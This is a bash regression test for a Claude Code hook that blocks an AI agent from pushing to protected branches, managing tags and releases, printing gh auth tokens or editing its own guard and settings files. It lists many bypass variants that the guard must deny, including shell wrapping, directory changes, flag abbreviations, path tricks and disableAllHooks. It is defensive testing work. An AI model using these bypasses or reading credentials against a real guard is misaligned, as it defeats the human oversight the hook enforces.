#!/usr/bin/env bash
# guard-main.sh の回帰テスト。
#
# ガードは、 入口（.claude/hooks/guard-main.sh）と主の script（.claude/hooks/guard_main.py）の組（#597）。 試験は黒箱で、
# 入口に JSON を渡して終了コード 2 を DENY と見る。 段 4 の作り直しで判定が変わった件は、 件の後ろの注釈に
# 「段 4 の作り直し（#597）で ALLOW」と、 変わった理由（誤検知の 4 種の ①〜④・決めること 12-a・13-a）を書く。
#
# **主張ではなく実行で確かめる。** 以前は「N ケース確認した」と PR 本文に
# 書くだけで、 次に直したとき同じ確認ができなかった。
#
#   bash scripts/ci/test_guard_main.sh
#
# 終了コード 0 で全件期待どおり、 1 で不一致あり、 2 で流せない（hook が無い・下の環境変数の値の誤り）。
#
# 件を組に分けて、 組を同時に流す（MirumeAI/.github#486。 1 件ずつ順に流すと、 900 件近くで 1 分を超え、 全部の
# Repository の検査と、 ほかの試験の中で流し直す回が延びた）。 出す行（落ちた件の行・最後の合格と不合格の数）は、
# 1 件ずつ順に流したときと同じ（件の順に並べ直して出す）。
#   GUARD_TEST_JOBS=<数>        組の数（1〜64）。 無ければ CPU の数（8 を上限）。 1 なら 1 件ずつ順に流す
#   GUARD_TEST_PART=<番>/<数>   一部だけ流す（ほかの試験の中と、 ガードが正本とバイトまで同じ呼び手の再利用 workflow の段で、
#                               呼び手の Repository の配線〔設定のフック〕だけを確かめるとき。 下の「件の数え方」）。 最後の行の
#                               形が変わり、 全部の件数として数えられない（全部の件は、 この Repository の正本の検査と、 ガードが
#                               正本と違う呼び手の再利用 workflow の段が、 これを渡さずに流す。 広さは guard_test_scope.py が
#                               決める。 #599）
# 件を足すときは、 今までどおり t・te・tt・ts の行を足す（どの組で流れても、 1 件ずつ順に流したときと同じ準備の後に、
# 同じ入力で流れる）。 判定を自分で書く件は tcheck で書き、 前の件の結果を見る件は grp_begin と grp_end で囲む。
set -uo pipefail
# 流す人の環境の GIT_ で始まる変数（GIT_DIR・GIT_WORK_TREE など）を外す（MirumeAI/.github#289）。 hook や
# `git rebase -x` から流すと、 試しの Repository に書くつもりの git が、 受け継いだ GIT_DIR の指す
# ほかの Repository に効く（Branch の切り替え・commit）
for _v in $(compgen -e); do case "$_v" in GIT_*) unset "$_v" ;; esac; done

# 検証する hook の場所。 **`CI_ROOT` があればそちらを見る。**
#
# 再利用 workflow から呼ぶとき、 この script は `.github` 側に置かれ、
# 検証したいのは **呼び出し側 Repository の hook** になる。 自分の場所から
# 辿るだけだと、 平台の hook を検証して「合格」と言ってしまう。
# `basic_checks.py` と `import_check.py` も同じ鍵を見ている。
_CI_ROOT="${CI_ROOT:-}"
if [ -n "$_CI_ROOT" ]; then
  HOOK="$(cd "$_CI_ROOT" && pwd)/.claude/hooks/guard-main.sh"
else
  HOOK="$(cd "$(dirname "${BASH_SOURCE[0]}")/../.." && pwd)/.claude/hooks/guard-main.sh"
fi
[ -f "$HOOK" ] || { echo "hook が見つかりません: $HOOK" >&2; exit 2; }

# ---- 組に分けて流す（#486）----
# 組は、 この script を子の処理として流し直した物。 どの組も script の全部（試しの Repository・設定・偽の python3
# などの準備）を自分の一時の dir で流し、 件は自分の番の物だけを流す。 なので、 どの件も、 1 件ずつ順に流したときと
# 同じ準備の後に、 同じ入力で流れる。 親は組を待ち、 落ちた件の行を件の順に並べ直して出し（組 1 が、 見出しなどの件の
# 外の行と件の位置を出す）、 合格と不合格の数を足して出す。 組が終わりまで流れなかった・組の数えた件の数が違う・流した
# 件が重なった・欠けた・件の外で合格と不合格を数えた（組の数だけ重なる）ときは、 それを不合格の件として足して出す。
_SELF="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)/$(basename "${BASH_SOURCE[0]}")"
_SHARD="${_GUARD_TEST_SHARD:-}"; _REC="${_GUARD_TEST_REC:-}"   # 組として流すときだけ、 親が渡す
_SI=0; _SN=1          # 組の番（0 から）と組の数
_PK=0; _PN=1; _PART=""   # 一部だけ流すときの件の組の番（0 から）と数
_bad() { echo "$1" >&2; exit 2; }
if [ -n "${GUARD_TEST_PART+x}" ]; then
  [[ "$GUARD_TEST_PART" =~ ^([1-9][0-9]{0,3})/([1-9][0-9]{0,3})$ ]] && [ "${BASH_REMATCH[1]}" -le "${BASH_REMATCH[2]}" ] \
    || _bad "GUARD_TEST_PART は <番>/<数>（1 ≤ 番 ≤ 数 ≤ 9999）にしてください: '$GUARD_TEST_PART'"
  _PK=$((BASH_REMATCH[1] - 1)); _PN=${BASH_REMATCH[2]}; _PART=1
fi
if [ -n "$_SHARD$_REC" ]; then
  # 組として流す。 組は最後の行を出さず、 終わりまで流れたら終了コード 3 で終わる（外から誤って渡しても、 一部だけを
  # 流して 0 で終わる形にならない）
  [[ "$_SHARD" =~ ^(0|[1-9][0-9]?)/([1-9][0-9]?)$ ]] && [ "${BASH_REMATCH[1]}" -lt "${BASH_REMATCH[2]}" ] && [ -d "$_REC" ] \
    || _bad "組の印（_GUARD_TEST_SHARD・_GUARD_TEST_REC）が違います（この script の親の処理だけが渡す）"
  _SI=${BASH_REMATCH[1]}; _SN=${BASH_REMATCH[2]}
else
  if [ -n "${GUARD_TEST_JOBS+x}" ]; then
    [[ "$GUARD_TEST_JOBS" =~ ^[1-9][0-9]?$ ]] && [ "$GUARD_TEST_JOBS" -le 64 ] \
      || _bad "GUARD_TEST_JOBS は 1〜64 の数にしてください: '$GUARD_TEST_JOBS'"
    _SN=$GUARD_TEST_JOBS
  else
    _SN="$(nproc 2>/dev/null || getconf _NPROCESSORS_ONLN 2>/dev/null)"
    [[ "$_SN" =~ ^[1-9][0-9]{0,5}$ ]] || _SN=1
    [ "$_SN" -le 8 ] || _SN=8
  fi
  [ -f "$_SELF" ] || _SN=1          # 流し直せない（標準入力から流したなど）ときは 1 件ずつ
  echo "検証する hook: $HOOK"
  echo "組の数: $_SN（GUARD_TEST_JOBS。 1 なら 1 件ずつ順に流す）"
  [ -z "$_PART" ] || echo "一部だけ流す: 件の組 $((_PK + 1))/$_PN と、 呼び手の設定を照らす件（GUARD_TEST_PART。 全部ではない）"
fi

# 最後の行（合格と不合格の数）。 一部だけ流したときは、 全部の件数として数えられない形にする（Required Verification の
# 道具は、 この行の形だけを件数として読む）
_summary() {
  if [ -n "$_PART" ]; then echo "合格 $1 / 不合格 $2（一部だけ: 件の組 $((_PK + 1))/$_PN と呼び手の設定の件。 全部の件数ではない）"
  else echo "合格 $1 / 不合格 $2"; fi
}

if [ -z "$_SHARD" ] && [ "$_SN" -gt 1 ]; then
  _REC="$(mktemp -d)" || exit 2
  _KIDS=""
  trap 'for _p in $_KIDS; do kill "$_p" 2>/dev/null; done; rm -rf "$_REC"' EXIT
  trap 'exit 130' INT; trap 'exit 143' TERM
  for ((_i = 0; _i < _SN; _i++)); do
    _GUARD_TEST_SHARD="$_i/$_SN" _GUARD_TEST_REC="$_REC" bash "$_SELF" < /dev/null > "$_REC/out.$_i" &
    _KIDS="$_KIDS $!"
  done
  PASS=0; FAIL=0; _NGS=""; _i=0; _tot=""; _sel=""
  for _p in $_KIDS; do
    wait "$_p"; _st=$?
    _sum="$(cat "$_REC/sum.$_i" 2>/dev/null)"
    if [ "$_st" -ne 3 ] || ! [[ "$_sum" =~ ^([0-9]+)\ ([0-9]+)\ ([0-9]+)\ ([0-9]+)\ ([0-9]+)$ ]]; then
      _NGS="$_NGS"$'\n'"組 $((_i + 1))/$_SN が終わりまで流れなかった（終了コード $_st）"
    else
      PASS=$((PASS + BASH_REMATCH[3])); FAIL=$((FAIL + BASH_REMATCH[4]))
      if [ -z "$_tot" ]; then _tot=${BASH_REMATCH[1]}; _sel=${BASH_REMATCH[2]}
      elif [ "${BASH_REMATCH[1]} ${BASH_REMATCH[2]}" != "$_tot $_sel" ]; then
        _NGS="$_NGS"$'\n'"組の数えた件の数が違う（前の組: $_tot 件のうち $_sel 件を流す・組 $((_i + 1)): ${BASH_REMATCH[1]} 件のうち ${BASH_REMATCH[2]} 件）"
      fi
      [ "${BASH_REMATCH[5]}" = 0 ] || _NGS="$_NGS"$'\n'"組 $((_i + 1))/$_SN で、 件の外で合格・不合格を ${BASH_REMATCH[5]} 回数えた（組の数だけ重なる。 tcheck か grp_begin・grp_end で件にする）"
    fi
    _i=$((_i + 1))
  done
  _KIDS=""
  if [ -n "$_tot" ]; then
    _dup="$(cat "$_REC"/ran.* 2>/dev/null | grep -v '^$' | sort -n | uniq -d | head -3 | tr '\n' ' ')"
    _cnt=$(( $(cat "$_REC"/ran.* 2>/dev/null | grep -v '^$' | sort -nu | wc -l) ))
    [ -z "$_dup" ] || _NGS="$_NGS"$'\n'"同じ件を 2 つの組で流した（件 ${_dup% }）"
    [ "$_cnt" -eq "$_sel" ] || _NGS="$_NGS"$'\n'"流した件の数が違う（$_cnt 件。 流すのは $_sel 件）"
  fi
  # 組 1 の出した行を順に出し、 件の位置に、 その件の落ちた行を置く
  _last=0
  while IFS= read -r _l || [ -n "$_l" ]; do
    case "$_l" in
      $'\037'*) _last=${_l#?}; [ ! -f "$_REC/ng.$_last" ] || cat "$_REC/ng.$_last" ;;
      *) printf '%s\n' "$_l" ;;
    esac
  done < "$_REC/out.0"
  # 組 1 が途中で終わっても、 ほかの組の落ちた件の行を落とさない（件の順に後ろに出す）
  for _f in "$_REC"/ng.*; do [ ! -e "$_f" ] || echo "${_f##*.}"; done | sort -n | while read -r _n; do
    [ "$_n" -le "$_last" ] || cat "$_REC/ng.$_n"
  done
  while IFS= read -r _m; do
    [ -z "$_m" ] || { printf '  NG  %s\n' "$_m"; FAIL=$((FAIL + 1)); }
  done <<< "$_NGS"
  echo
  _summary "$PASS" "$FAIL"
  [ "$FAIL" -eq 0 ]; exit $?
fi

# ---- 件の数え方（#486）----
# 件は t・te・tt・ts・tcheck の 1 回（grp_begin から grp_end までは、 まとめて 1 件）。 件の通し番号は、 どの組でも同じ
# （どの組も script の全部を流すので）。 一部だけ流すとき（GUARD_TEST_PART=<番>/<数>）は、 通し番号を <数> で割った
# 余りが <番>−1 の件と、 always_begin から always_end までの件（呼び手の Repository の設定を照らす件）を流す。 組には、
# 流す件を順に配る。
_U=0; _S=0; _UNIT=0; _MINE=0; _G=""; _ALW=""; _RAN=""; _BASE=0; _STRAY=0
_close_unit() {   # 前の件の間に数えた合格・不合格が、 この組で流した件の物でなければ、 件の外で数えた物として数える
  [ "$_MINE" = 1 ] || _STRAY=$((_STRAY + PASS + FAIL - _BASE))
  _BASE=$((PASS + FAIL))
}
_start_unit() {
  _close_unit
  _U=$((_U + 1)); _UNIT=$_U; _MINE=0
  if [ -n "$_ALW" ] || [ $(((_U - 1) % _PN)) -eq "$_PK" ]; then
    _S=$((_S + 1))
    if [ $(((_S - 1) % _SN)) -eq "$_SI" ]; then _MINE=1; _RAN="$_RAN $_U"; fi
  fi
  if [ -n "$_SHARD" ] && [ "$_SI" -eq 0 ]; then printf '\037%s\n' "$_U"; fi   # 件の位置（親が、 落ちた件の行を置く）
}
_mine() { [ -n "$_G" ] || _start_unit; [ "$_MINE" = 1 ]; }   # 件を始め（grp の中では始めない）、 この組で流すなら 0
grp_begin() { _start_unit; _G=1; }    # grp_end までを 1 件として同じ組で流す（前の件の結果を後の件が見るとき）
grp_end() { _G=""; }
always_begin() { _ALW=1; }             # always_end までの件は、 一部だけ流すときも流す
always_end() { _ALW=""; }
_ng() {   # 落ちた件の行（printf の形）。 組では、 親が件の順に並べ直すので、 件の番号の置き場に書く
  if [ -n "$_SHARD" ]; then printf "$@" >> "$_REC/ng.$_UNIT"; else printf "$@"; fi
}
# 判定を自分で書く件。 2 つめからの命令が 0 で終われば合格、 そうでなければ 1 つめの文を落ちた件の行に出す
tcheck() {
  _mine || return 0
  local msg="$1"; shift
  if "$@"; then PASS=$((PASS + 1)); else FAIL=$((FAIL + 1)); _ng '  NG  %s\n' "$msg"; fi
}
_finish() {
  _close_unit
  if [ -n "$_SHARD" ]; then
    printf '%s\n' $_RAN > "$_REC/ran.$_SI"
    printf '%s %s %s %s %s\n' "$_U" "$_S" "$PASS" "$FAIL" "$_STRAY" > "$_REC/sum.$_SI"
    exit 3
  fi
  echo
  _summary "$PASS" "$FAIL"
  [ "$FAIL" -eq 0 ]
}

PASS=0; FAIL=0
WORK="$(mktemp -d)"
trap 'rm -rf "$WORK"' EXIT

# 保護 Branch 上の Repository と、 作業 Branch 上の Repository を用意する
setup_repo() {
  local dir="$1" branch="$2"
  mkdir -p "$dir"; git -C "$dir" init -q -b main
  git -C "$dir" -c user.email=t@e -c user.name=t commit -q --allow-empty -m init
  [ "$branch" = "main" ] || git -C "$dir" switch -q -c "$branch"
}
setup_repo "$WORK/on_main" main
setup_repo "$WORK/on_feature" feature/1-x
# 作業 Branch の形でない Branch（LEGACY の長期 Branch に見立てた名前と demo。 案件の名前は使わない）と、
# ほかの作業 Branch の形（fix/・experiment/）
setup_repo "$WORK/on_legacy" legacy_line
setup_repo "$WORK/on_demo" demo
setup_repo "$WORK/on_fix" fix/2-y
setup_repo "$WORK/on_exp" experiment/3-z
# 名前に区切りの字（& と |）がある Repository（引用・逃がした区切りの字で cd の読み方を変えない）
setup_repo "$WORK/f&x" feature/1-x
setup_repo "$WORK/m|y" main
# upstream がある作業 Branch（名前に / がある）と、 upstream が main の作業 Branch
setup_upstream() {
  local dir="$1" branch="$2" up="$3"
  setup_repo "$dir" "$branch"
  git -C "$dir" remote add origin https://example.invalid/repo.git   # 無いと upstream が解決できない
  git -C "$dir" update-ref "refs/remotes/origin/$up" HEAD
  git -C "$dir" config "branch.$branch.remote" origin
  git -C "$dir" config "branch.$branch.merge" "refs/heads/$up"
}
setup_upstream "$WORK/up_work" feature/4-w feature/4-w
setup_upstream "$WORK/up_main" feature/5-v main
# 設定で送り先が決まる Repository（push.default=matching・remote.<名前>.push）
mkdir -p "$WORK/unborn"; git -C "$WORK/unborn" init -q -b main        # 最初の commit の前の main
setup_repo "$WORK/up_cfg_main" feature/8-s                             # upstream の設定だけがある（追跡用の ref が無い）
git -C "$WORK/up_cfg_main" config branch.feature/8-s.remote origin
git -C "$WORK/up_cfg_main" config branch.feature/8-s.merge refs/heads/main
setup_repo "$WORK/matching" feature/6-u
git -C "$WORK/matching" config push.default matching
setup_repo "$WORK/rpush" feature/7-t
git -C "$WORK/rpush" config remote.origin.push "refs/heads/x:refs/heads/x"
# 手元にあるタグ（タグの push・削除・付け替えの場面に使う。 この一時の Repository の中だけ）
git -C "$WORK/on_feature" tag v0.9.0

run_hook() {
  local cmd="$1" cwd="$2" tool="${3:-Bash}"
  local payload
  payload="$(python3 -c '
import json,sys
t,c=sys.argv[1],sys.argv[2]
key={"NotebookEdit":"notebook_path"}.get(t, "file_path" if t in ("Edit","Write","MultiEdit") else "command")
print(json.dumps({"tool_name":t,"tool_input":{key:c}}))' "$tool" "$cmd")"
  # GUARD_HOME があれば、 家の道をそれにして流す（Core の置き場の試験。 ほかの試験は家の道を変えない）。 いまのセッションの
  # project（CLAUDE_PROJECT_DIR）は、 GUARD_CPD があればそれ、 無ければ空にする（流す人の環境で判定が変わらないように。 #594）
  ( cd "$cwd" && printf '%s' "$payload" | HOME="${GUARD_HOME:-$HOME}" CLAUDE_PROJECT_DIR="${GUARD_CPD:-}" bash "$HOOK" >/dev/null 2>&1 )
  [ $? -eq 2 ] && echo DENY || echo ALLOW
}

# 落ちたときの表示で、 一時の作業場所の道を伏せる（CI の記録に手元の道を出さない）
_m() { local s="$1"; printf '%s' "${s//"$WORK"/<WORK>}"; }

t() {
  _mine || return 0
  local exp="$1" cmd="$2" cwd="${3:-$WORK/on_feature}" tool="${4:-Bash}"
  local got; got="$(run_hook "$cmd" "$cwd" "$tool")"
  if [ "$got" = "$exp" ]; then PASS=$((PASS+1));
  else FAIL=$((FAIL+1)); _ng '  NG  期待=%-5s 実際=%-5s  %s\n' "$exp" "$got" "$(_m "$cmd")"; fi
}

echo "== 素直な書き方 =="
t DENY  "git push origin main"
t DENY  "git push origin HEAD:main"
t DENY  "git push origin refs/heads/main"
t DENY  "git push --force origin feature/1-x"

echo "== 検証で実証された回避 =="
t DENY  "git push origin HEAD:refs/heads/main"
t DENY  "git push origin +main"
t DENY  "git push origin +HEAD:main"
t DENY  "git push origin main:main"
t DENY  "git push --force-with-lease origin main"
t DENY  "git push --force-if-includes origin main"
t DENY  "git push up main"
t DENY  "git -C $WORK/on_main commit -m x"
t DENY  "git -c user.name=x push origin main"
t DENY  "git push origin :main"
t DENY  "git push origin --delete main"
t DENY  "git push -d origin main"
t DENY  "git push --mirror origin"
t DENY  "git push origin  main"

echo "== 先頭の飾りによる回避 =="
t DENY  "env git push origin main"
t DENY  "command git push origin main"
t DENY  "/usr/bin/git push origin main"
t DENY  "(git push origin main)"
t DENY  "{ git push origin main; }"
t DENY  "bash -c 'git push origin main'"
t DENY  "sh -c \"git push origin main\""
t DENY  "eval 'git push origin main'"
t DENY  "\\git push origin main"
t DENY  "sudo git push origin main"

echo "== cwd を変える回避 =="
t DENY  "cd $WORK/on_main && git commit -m x"
t DENY  "cd $WORK/on_main && git push"
t DENY  "git -C $WORK/on_main push"

echo "== 保護Branch 上での操作 =="
t DENY  "git commit -m x"          "$WORK/on_main"
t DENY  "git commit -n -m x"       "$WORK/on_main"
t DENY  "git commit --amend"       "$WORK/on_main"
t DENY  "git merge feature/x"      "$WORK/on_main"
t DENY  "git push"                 "$WORK/on_main"
t DENY  "git add . && git commit -m x" "$WORK/on_main"

echo "== gh による回避 =="
t DENY  "gh api repos/o/r/issues -f title=x"
t DENY  "gh api repos/o/r/issues --method=POST -f title=x"
t DENY  "gh api -XPOST repos/o/r/issues"
t DENY  "gh api repos/o/r/contents/f.md --input body.json"
t DENY  "gh api graphql -f query='mutation{ x }'"
t DENY  "gh repo edit MirumeAI/PDM --visibility public"
t DENY  "gh release create v1.0.0"
t DENY  "gh secret set FOO --body bar"
t DENY  "gh workflow run deploy.yml"
t DENY  "gh pr merge 1 --admin"

echo "== gh pr merge は GitHub Actions の結果で止めない =="
# Actions は merge の前提ではない（2026-10-19 の人の判断）。 check の結果を
# 問い合わせず、 保護の迂回（--admin。上の場面）と、 head を固定しない merge（#594。 下の「守りの穴を塞ぐ」）を止める。
t ALLOW "gh pr merge 99999 --squash --match-head-commit 0123456789abcdef0123456789abcdef01234567"
t ALLOW "gh pr merge --squash --match-head-commit 0123456789abcdef0123456789abcdef01234567"

echo "== ガード自身の書き換え =="
t DENY  ".claude/hooks/guard-main.sh"   "$WORK/on_feature" Edit
t DENY  ".claude/settings.json"         "$WORK/on_feature" Write
# settings.local.json に disableAllHooks を書くと、個人設定のガードまで止まる
t DENY  ".claude/settings.local.json"   "$WORK/on_feature" Write
t DENY  "$WORK/on_feature/.claude/settings.local.json" "$WORK/on_feature" Edit
# 同じファイルを別の書き方で指しても止める（道は照らす前に正規化する）
t DENY  ".claude//settings.json"        "$WORK/on_feature" Write
t DENY  "$WORK/on_feature/.claude/./hooks/guard-main.sh" "$WORK/on_feature" Edit
t DENY  "$WORK/on_feature/.claude/hooks/../settings.json" "$WORK/on_feature" Write
t DENY  '.claude\settings.local.json'   "$WORK/on_feature" Write
t DENY  ".claude/Settings.json"         "$WORK/on_feature" Write
t DENY  ".claude/settings.json "        "$WORK/on_feature" Write
t DENY  ".claude./hooks/guard-main.sh"  "$WORK/on_feature" Edit
t DENY  ".claude/hooks/guard-main.sh"   "$WORK/on_feature" MultiEdit
t DENY  ".claude/hooks/x.ipynb"         "$WORK/on_feature" NotebookEdit
# ふつうのファイルは、 正規化しても止めない
t ALLOW "src/pdm/../pdm/cli/test.py"    "$WORK/on_feature" Edit
t ALLOW "docs/claude/settings.json"     "$WORK/on_feature" Write

echo "== タグは人が打つ（Product Release のタグ） =="
# 新しい Product Release のタグを打つ・消す・付け替えるのは Core の maintainer（人）だけ。
# Agent の作成・削除・付け替えと、 タグの push を止める。
t DENY  "git tag v1.2.3"
t DENY  "git tag -a v1.2.3 -m release"
t DENY  "git tag -s v1.2.3 -m release"
t DENY  "git tag -am release v1.2.3"
t DENY  "git tag -f v0.9.0 HEAD"
t DENY  "git tag -d v0.9.0"
t DENY  "git tag --delete v0.9.0"
t DENY  "git tag v1.2.3 HEAD~1"
t DENY  "git -C $WORK/on_feature tag v1.2.3"
t DENY  "bash -c 'git tag v1.2.3'"
t DENY  "git push origin --tags"
t DENY  "git push --follow-tags origin feature/1-x"
t DENY  "git push origin v0.9.0"
t DENY  "git push origin refs/tags/v1.2.3"
t DENY  "git push origin :refs/tags/v0.9.0"
t DENY  "git push origin :v0.9.0"
t DENY  "git push origin --delete v1.2.3"
t DENY  "git update-ref refs/tags/v0.9.0 HEAD"
# 並べ方・形の旗は一覧にしない（名前と並べると git はタグを作る）
t DENY  "git tag --sort=refname v1.2.3"
t DENY  "git tag --sort refname v1.2.3"
t DENY  "git tag -i v1.2.3"
t DENY  "git tag --format='%(refname)' v1.2.3"
t DENY  "git tag --column v1.2.3"
t DENY  "git tag --color v1.2.3"
t DENY  "git tag --omit-empty v1.2.3"
t DENY  "git tag --sort=-v:refname v1.2.3 HEAD~1"
# refspec の短い形・旗の略・設定による push
t DENY  "git push origin tags/v0.9.0"
t DENY  "git push origin --tag"
t DENY  "git push origin :tags/v0.9.0"
t DENY  "git push origin --del tags/v0.9.0"
t DENY  "git push origin --dele v1.2.3"
t DENY  "git -c push.followTags=true push origin feature/1-x"
t DENY  "git push --follow origin feature/1-x"
t DENY  "git push origin 'refs/*:refs/*'"
# 手元に無い LEGACY のタグ（案件の接頭辞つき・archive）の削除
t DENY  "git push origin --delete zz/v1.0.0"
t DENY  "git push origin :zz/v1.0.0"
t DENY  "git push origin --delete archive/zz"
# 確かめを通らない Release・タグの作成（gh）
t DENY  "gh release -R o/r create v1.2.3"
t DENY  "gh release new v1.2.3"
# Release を作る・変える・消す・物を載せるのは人だけ。 読む・取る命令は止めない（取る道具 release_bundle.py が使う。 #682）
t DENY  "gh release delete v1.2.3 --repo o/r"
t DENY  "gh release delete-asset v1.2.3 a.whl --repo o/r"
t DENY  "gh release edit v1.2.3 --repo o/r --draft=false"
t DENY  "gh release upload v1.2.3 a.whl --repo o/r"
t DENY  "gh release create v1.2.3 --repo o/r --verify-tag --title 'Product Release v1.2.3' --notes-file notes.md assets/a.whl"
t ALLOW "gh release list --repo o/r"
t ALLOW "gh release view v1.2.3 --repo o/r --json tagName,isDraft,assets"
t ALLOW "gh release download v1.2.3 --repo o/r --dir /tmp/x"
# 記録を消す・移す・資格情報を出す・外の物を入れる gh の命令は、 作業 Branch の上でも止める（#770。 決定 AU-1-a）
t DENY  "gh issue delete 12 --yes"
t DENY  "gh issue delete 12 --repo o/r --yes"
t DENY  "gh -R o/r issue transfer 12 o/other"
t DENY  "gh issue transfer 12 o/other" "$WORK/on_main"
t DENY  "gh label delete bug --yes"
t DENY  "gh label clone o/src --force"
t DENY  "gh label clone o/src -f"
t DENY  "gh label clone o/src --force=true"
t DENY  "gh project delete 3 --owner o"
t DENY  "gh auth token"
t DENY  "gh auth token --hostname github.com"
t DENY  "gh auth status --show-token"
t DENY  "gh auth status -t"
t DENY  "T=\"\$(gh auth token)\" && echo ok"
t DENY  "gh auth token | head -c 4"
t DENY  "gh extension install o/gh-x"
t DENY  "gh ext install o/gh-x"
t DENY  "gh extensions install o/gh-x"
t DENY  "python3 -c 'import subprocess; subprocess.run([\"gh\", \"issue\", \"delete\", \"12\"])'"
# 読む形と、 止めない線の外（cache の削除・run の取り消しは記録を失わない）
t ALLOW "gh issue view 12 --json state"
t ALLOW "gh label list --json name"
t ALLOW "gh label clone o/src"
t ALLOW "gh label clone o/src --force=false"
t ALLOW "gh auth status"
t ALLOW "gh extension list"
t ALLOW "gh project list --owner o"
t ALLOW "gh cache delete --all"
t ALLOW "gh run cancel 123"
t DENY  "gh api repos/o/r/git/refs --field=ref=refs/tags/v1.2.3"
t DENY  "gh api repos/o/r/git/refs -fref=refs/tags/v1.2.3"
t DENY  "gh api repos/o/r/releases --raw-field=tag_name=v1.2.3"
t DENY  "gh api repos/o/r/git/refs -Fref=refs/tags/v1.2.3"
t DENY  "gh api -iXPOST repos/o/r/git/refs"
# 一括上書き・force の旗の略
t DENY  "git push --m origin"
t DENY  "git push --mirr origin"
t DENY  "git push --al origin"
t DENY  "git push --pru origin"
t DENY  "git push --forc origin feature/1-x"
t DENY  "git push --force-w origin feature/1-x"
t DENY  "git push --force-i origin feature/1-x"

echo "== 通常の作業は通る =="
t ALLOW "git tag -l 'v*' --sort=-v:refname"
t ALLOW "git tag --sort=-creatordate"
t ALLOW "git tag --format='%(refname:short)'"
t ALLOW "git tag -l --format='%(refname:short)' 'v0.4*'"
t ALLOW "git tag --column"
t ALLOW "git tag -n --sort=-v:refname"
t ALLOW "git tag --merged main v1.2.3"
t ALLOW "gh api repos/o/r/git/refs/tags"
t ALLOW "gh api repos/o/r/releases --paginate"
t ALLOW "git push --atomic origin feature/1-x"
t ALLOW "git push --no-verify origin feature/1-x"
t ALLOW "git tag"
t ALLOW "git tag -l"
t ALLOW "git tag --list 'v*'"
t ALLOW "git tag -n"
t ALLOW "git tag --contains HEAD"
t ALLOW "git tag --points-at HEAD"
t ALLOW "git tag -v v0.9.0"
t ALLOW "git push origin --delete feature/old"
# ---- 作業 Branch の形でない Branch はすべて守る（development-docs #220）----
t DENY  "git push origin --delete v2-old-branch"
t DENY  "git commit -m x"                    "$WORK/on_legacy"
t DENY  "git merge feature/1-x"              "$WORK/on_legacy"
t DENY  "git push"                           "$WORK/on_legacy"
t DENY  "git push origin HEAD"               "$WORK/on_legacy"
t DENY  "git push origin HEAD"               "$WORK/on_main"
t DENY  "git push origin legacy_line"
t DENY  "git push origin feature/1-x:legacy_line"
t DENY  "git push origin HEAD:refs/heads/legacy_line"
t DENY  "git push origin --delete legacy_line"
t DENY  "git push origin :legacy_line"
t DENY  "git push origin demo"
t DENY  "git commit -m x"                    "$WORK/on_demo"
t DENY  "git push --repo=origin main"
t DENY  "git push --repo origin main"
t DENY  "git push -o ci.skip origin main"
t DENY  "git push origin refs/notes/commits"
t DENY  "git push"                           "$WORK/up_main"
t DENY  "git branch -f legacy_line HEAD"
t DENY  "git branch -D legacy_line"
t DENY  "git branch -m legacy_line"
t DENY  "git branch -f main HEAD"
t DENY  "git update-ref refs/heads/legacy_line HEAD"
t DENY  "git update-ref -d refs/heads/main"
t ALLOW "git push origin HEAD"
t ALLOW "git push"                           "$WORK/up_work"
t ALLOW "git push origin HEAD:refs/heads/feature/1-x"
t ALLOW "git push -o ci.skip origin feature/1-x"
t ALLOW "git push --repo=origin feature/1-x"
t ALLOW "git push origin fix/2-y:fix/2-y"
t ALLOW "git push origin experiment/3-z"
t ALLOW "git commit -m x"                    "$WORK/on_fix"
t ALLOW "git commit -m x"                    "$WORK/on_exp"
t ALLOW "git branch -D feature/old"
t ALLOW "git branch -a"
t ALLOW "git branch --merged main"
t ALLOW "git branch -f feature/1-x HEAD"
t ALLOW "git update-ref refs/heads/feature/1-x HEAD"
t ALLOW "git pull --ff-only"                 "$WORK/on_main"
# 子命令の後ろの -C・-c と、 git branch の長い旗の略（MirumeAI/.github#97 の Reviewer A の所見）
t DENY  "git branch -C feature/1-x main"
t DENY  "git branch -c feature/1-x legacy_line"
t DENY  "git branch --del main"
t DENY  "git branch --dele legacy_line"
t DENY  "git branch --mov main"
t DENY  "git branch --cop feature/1-x main"
t DENY  "git branch --forc main HEAD"
t DENY  "git branch -m feature/9-q"          "$WORK/on_main"
t DENY  "git commit -C HEAD"                 "$WORK/on_main"
t ALLOW "git branch -m feature/9-q"          "$WORK/on_feature"
t ALLOW "git branch --format='%(refname)'"
t ALLOW "git branch --contains HEAD"
t ALLOW "git branch --list 'feature/*'"
# 送り先の HEAD・--branches・設定で送り先が決まる push・追跡用の ref
t DENY  "git push origin feature/1-x:HEAD"
t DENY  "git push --branches origin"
t DENY  "git push --bran origin"
t DENY  "git -c push.default=matching push"
t DENY  "git -c remote.origin.push=refs/heads/x:refs/heads/x push"
t DENY  "git push"                           "$WORK/matching"
t DENY  "git push origin"                    "$WORK/rpush"
t DENY  "git update-ref refs/remotes/origin/main HEAD"
t ALLOW "git -c push.default=current push"
# 生まれていない main・追跡用の ref の無い upstream・update-ref の略と大文字（Reviewer B の所見）
t DENY  "git commit -m first"                "$WORK/unborn"
t DENY  "git push"                           "$WORK/up_cfg_main"
t DENY  "git update-ref --stdi"
t DENY  "git update-ref refs/HEADS/main HEAD"
t DENY  "git update-ref REFS/TAGS/v9.9.9 HEAD"
# 値を取る git 全体の旗（Reviewer B の MINOR-6）
t DENY  "git --git-dir .git push origin main"           "$WORK/on_main"
t DENY  "git --git-dir=$WORK/on_main/.git --work-tree=$WORK/on_main commit -m x"
t DENY  "git --work-tree . commit -m x"                 "$WORK/on_main"
t DENY  "git --namespace x push origin main"
t DENY  "git --config-env=remote.origin.push=V push"
t DENY  "git --config-env push.default=V push"
t DENY  "git --unknown-global-flag push origin feature/1-x"
t ALLOW "git --git-dir=.git status"
t ALLOW "git --no-pager log --oneline -1"
t ALLOW "git -P diff main...HEAD"
t ALLOW "git --namespace x push origin feature/1-x"
# update-ref の --stdin の短い略・--delete HEAD（Reviewer A の確かめ直しの所見）
t DENY  "git update-ref --s"
t DENY  "git update-ref --st"
t DENY  "git push origin --delete HEAD"
t ALLOW "git push origin feature/1-x"
t ALLOW "git push -u origin fix/2-y"
t ALLOW "git commit -m 'work'"
t ALLOW "git status"
t ALLOW "git log --oneline main"
t ALLOW "git diff main...HEAD"
t ALLOW "gh api repos/MirumeAI/PDM"
t ALLOW "gh pr create --base main --title x"
t ALLOW "gh pr list"
t ALLOW "gh issue view 1"
t ALLOW "ls -la"
